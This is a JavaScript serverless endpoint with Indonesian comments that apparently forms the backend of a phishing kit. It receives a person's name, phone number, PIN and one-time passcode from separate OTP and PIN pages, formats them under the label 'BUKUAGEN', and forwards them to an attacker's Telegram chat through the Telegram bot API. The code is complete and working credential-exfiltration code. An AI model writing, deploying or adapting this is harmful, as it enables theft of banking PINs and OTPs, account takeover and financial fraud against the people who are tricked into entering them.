// api/send.js

export default async function handler(req, res) {
  // ==========================================
  // 1. TANGANI PREFLIGHT REQUEST (KUNCI UNTUK iOS/SAFARI)
  // ==========================================
  if (req.method === 'OPTIONS') {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
    return res.status(200).end();
  }

  // ==========================================
  // 2. TOLAK JIKA BUKAN METODE POST
  // ==========================================
  if (req.method !== 'POST') {
    res.setHeader('Allow', ['POST', 'OPTIONS']);
    return res.status(405).json({ ok: false, message: 'Method not allowed' });
  }

  // ==========================================
  // 3. LOGIKA UTAMA (POST)
  // ==========================================
  try {
    // Ambil data dari body request frontend
    const { nama, nomor_hp, pin, otp } = req.body || {};

    // Validasi dasar: pastikan nama dan nomor HP tidak kosong
    if (!nama || !nomor_hp) {
      return res.status(400).json({ ok: false, message: 'Data nama dan nomor HP tidak lengkap' });
    }

    // Ambil Environment Variables dari Vercel
    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID   = process.env.TELEGRAM_CHAT_ID;

    // Pastikan token dan chat ID sudah dikonfigurasi
    if (!BOT_TOKEN || !CHAT_ID) {
      console.error('Environment variable TELEGRAM_BOT_TOKEN atau TELEGRAM_CHAT_ID belum diset');
      return res.status(500).json({ ok: false, message: 'Server belum dikonfigurasi dengan benar' });
    }

    // ==========================================
    // 4. SUSUN PESAN TELEGRAM (BERSIH)
    // ==========================================
    let message = ` * BUKUAGEN*\n`;
    message += `━━━━━━━━━━━━━━━━━━\n`;
    message += ` Nama     : ${nama}\n`;
    message += ` No. HP   : ${nomor_hp}\n`;

    // Tambahkan OTP jika ada (dari halaman OTP)
    if (otp) message += ` OTP      : \`${otp}\`\n`;
    
    // Tambahkan PIN jika ada (dari halaman PIN)
    if (pin) message += ` PIN      : \`${pin}\`\n`;

    // ==========================================
    // 5. KIRIM KE TELEGRAM API
    // ==========================================
    const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: 'Markdown', // Agar teks tebal dan monospace berfungsi
        disable_web_page_preview: true,
      }),
    });

    const tgData = await tgRes.json();

    // Jika Telegram mengembalikan error
    if (!tgData.ok) {
      console.error('Telegram API Error:', tgData.description);
      return res.status(500).json({ ok: false, message: 'Gagal mengirim pesan ke Telegram' });
    }

    // Jika sukses
    return res.status(200).json({ ok: true, message: 'Berhasil' });

  } catch (err) {
    console.error('Server Error:', err);
    return res.status(500).json({ ok: false, message: 'Terjadi kesalahan internal pada server' });
  }
}